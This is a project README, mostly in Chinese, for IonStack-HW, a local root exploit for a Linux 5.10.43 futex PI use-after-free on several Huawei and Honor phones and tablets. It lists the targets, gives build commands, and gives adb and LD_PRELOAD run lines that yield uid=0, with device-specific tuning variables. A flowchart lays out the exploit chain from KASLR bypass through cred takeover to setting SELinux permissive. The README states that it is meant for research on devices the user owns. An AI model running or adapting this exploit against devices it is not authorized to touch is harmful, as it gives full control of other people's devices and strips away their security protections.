
# IonStack-HW — CVE-2026-43499 (Huawei / Kirin, Linux 5.10.43)


华为 5.10.43 futex PI 提权框架。

> 授权范围：仅用于研究者**自有设备**的安全研究 。不得用于未授权系统。 本项目不对使用者产生的任何法律责任和财产损失负责


> 如果这个项目对你有帮助，欢迎通过爱发电支持持续开发：[爱发电](https://ifdian.net/a/aoimi_developer)

> 相关项目 [Hagisk Manager](https://github.com/qwe28256/Hagisk)

## Supported Targets 

| 机型 | 系统 | 内核 | 状态 |
|---|---|---|---|
| [Huawei Nova 6 5G（WLZ-AN00）](https://github.com/qwe28256/IonStack-HW/releases/tag/WLZ-AN00_5G) | HarmonyOS 4.2 | 5.10.43 | OK |
| [Huawei MatePad Pro 10.8 WiFi（MRX-W19）](https://github.com/qwe28256/IonStack-HW/releases/tag/MRX-W19_WiFi) | HarmonyOS 4.2.0.208（104.2.0.208C00） | 5.10.43 | OK |
| [Huawei Mate 40 Pro 5G（NOH-AN00）](https://github.com/LuckyEnough-Z/NOH-AN00-temp-root-magisk) | HarmonyOS 4.0.0.136 | 5.10.43 | 移植完成（真机 uid=0/Magisk live；运行需 `TWO_REQUEUE=1`） |
| [Huawei Mate 30 Pro 4G（LIO-AL00）](https://github.com/djakh564/LIO-AL00-Proot) | HarmonyOS 4.2.0.136 | 5.10.43 | 移植完成（真机 uid=0/permissive/Magisk/KSU，6.8h 稳定） |
| [HONOR 30 Pro（EBG-AN00）](https://github.com/WM-BT/IonStack-EBG) | HarmonyOS 4.2.0.121 | 5.10.43 | 移植完成（真机 uid=0/permissive/Magisk/Zygisk/LSPosed） |
| [HONOR V30 Pro（OXF-AN10）](https://github.com/jacket98/oxf-an10-port) | HarmonyOS 4.0.0.118 | 5.10.43 | 移植完成（移植层基于 EBG，真机 5 连成功） |


## 文档地图

| 文件 | 内容 |
|---|---|
| [ARCHITECTURE.md](ARCHITECTURE.md) | 模块职责、规范、**移植契约** |
| [OPTIMIZATION.md](OPTIMIZATION.md) | 记录 /数据 /归因 |
| [next.md](next.md) | 进展与变更日志 |
| NOTICE / LICENSE | 许可 |

## 能力

- DAC + MAC Full Permissive
- 稳定性：fake_task 加固 + 安全 miss 重试后，浸泡越过全部历史崩溃窗口。

## 构建

```
make            # default
make hu         # hu client
make clean
```

产物：`build/Target/bin/cve-2026-43499`（= `cve.so`）、`cve-exp64`。


## 运行

```
adb push build/Target/bin/cve-2026-43499 /data/local/tmp/cve.so
adb shell 'LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 /system/bin/true'
adb shell '/dev/.hagisk_dev/hu -c id'      # uid=0(root) ... context=u:r:shell:s0
```

环境变量：`EXP_LOG=1`（日志 `/data/local/tmp/exp.log`）、`EXPLOIT_ATTEMPTS`、
`DIAG_READ=1`（CFI 后只读诊断）、`SLIDE_ONLY=1`（仅 KASLR）。

NOH-AN00（`make PROJECT=NOH-AN00`）真机验证过的配置：

```
adb shell 'LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 EXP_SYNC_LOG=1 \
  SLIDE_BASE=0x<trace_dump 结果> HOG_MB=384 TWO_REQUEUE=1 EXP_NO_SYSCALL_CHECK=1 \
  KERNEL_PAGE_TRIES=3 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off \
  SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 ROOT_SHELL_ONLY=1 KEEP_PERM=1 \
  /system/bin/true'
```

`TWO_REQUEUE=1` 是 NOH 的必需路径（EDEADLK 回滚后再 requeue，见 HANDOFF §7）。

## 代码布局

```
src/
  common.h offset.h vmemmap.c      共享支持（sparsemem/struct-page）
  kernelsnitch/                    futex 哈希侧信道（vendored）
  targets/WLZ-AN00/
    target.h                       Target Offset
    fops.c                         orchestration：CFI + cred/rootsvc
    relay.c/.h                     root shell relay / pty / hu / cgroup
    selinux_spoof.c/.h             scratch /  policydb / permissive / sidtab
    hvc_rw.c/.h                    configfs 16MB  arb-rw + owned-page scan
    util.c slide.c api.c root.c main.c preload.c hu.c utils.h common.h
    exp64/                         EL0 stamp/trigger
```


## 利用链

```mermaid

flowchart TD
    A[Environment and target validation] --> B[KASLR slide determination]
    B --> C[KernelSnitch MM observation]
    C --> D[Order-3 page reclaim/absorb heap grooming]
    D --> E[Futex-PI UAF triggering]
    E --> F[Dangling waiter management]
    F --> G[exp64 pselect6 primitive encapsulation/stamping]
    G --> H[sched_setattr chained write / rb_set_parent write path]
    H --> I[ashmem_misc.fops target identification]
    I --> J[configfs arbitrary read/write channel]
    J --> K[CFI repair/restoration]
    K --> L[Two-stage cred takeover]
    L --> M[hvc3 policydb permissive transition]
    M --> N[Relay deployment]
    N --> O[Cleanup and state verification]

```

## 已知硬约束（详见 OPTIMIZATION.md）

- slab 对象**读**被 HARDENED_USERCOPY 阻断；`usercopy_fallback`/`bypass` 只读
  （PRMEM），无法开启 slab 读。
- vmemmap/struct-page 经 configfs 读会 fault ⇒ pipe phys-r/w 路由不可用（已删）。
- reclaim 命中概率性；stamp/trigger 存在固有极窗竞态。当前以 fake_task 加固 +
  `ret=0` 安全重试 + 窗口收紧为最优可行解。

---
